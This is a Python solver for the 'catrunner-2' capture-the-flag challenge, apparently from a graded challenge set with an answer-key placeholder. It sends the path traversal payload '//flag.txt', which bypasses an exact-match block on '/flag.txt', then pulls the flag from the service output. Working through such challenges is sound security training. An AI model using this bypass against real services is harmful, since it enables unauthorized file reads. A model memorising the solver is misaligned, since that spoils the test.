# Solver for catrunner-2 (path traversal via normpath-preserved double slash).
# Protocol: service prints a prompt ending in "$ cat " and reads one line.
# Payload "//flag.txt": os.path.abspath keeps the leading "//" (POSIX normpath),
# so the exact-match block on "/flag.txt" is bypassed, while the kernel resolves
# "//flag.txt" to /flag.txt for isfile() and for `cat`.
# Usage: python3 -I catrunner-2.py   (stdin/stdout are the remote service pipe)
import os
import select
import sys

PAYLOAD = "//flag.txt"
PROMPT = b"$ cat "


def read_some(timeout):
    r, _, _ = select.select([sys.stdin.buffer], [], [], timeout)
    if not r:
        return None
    data = os.read(sys.stdin.fileno(), 4096)
    return data  # b"" means EOF


def main():
    buf = b""
    # Wait for the prompt (bounded).
    for _ in range(100):
        chunk = read_some(3.0)
        if chunk is None:
            break
        if chunk == b"":
            break
        buf += chunk
        if PROMPT in buf:
            break

    sys.stdout.write(PAYLOAD + "\n")
    sys.stdout.flush()

    out = b""
    while True:
        chunk = read_some(3.0)
        if chunk is None or chunk == b"":
            break
        out += chunk

    text = out.decode("utf-8", "replace")
    for line in text.splitlines():
        s = line.strip()
        if s.startswith("⟦answer:alpacahack-daily/files/catrunner-2/catrunner-2-solver.py#1⟧"):
            sys.stderr.write(s + "\n")
            return
    sys.stderr.write("flag not found in output; raw output follows\n")
    sys.stderr.write(text + "\n")


if __name__ == "__main__":
    main()
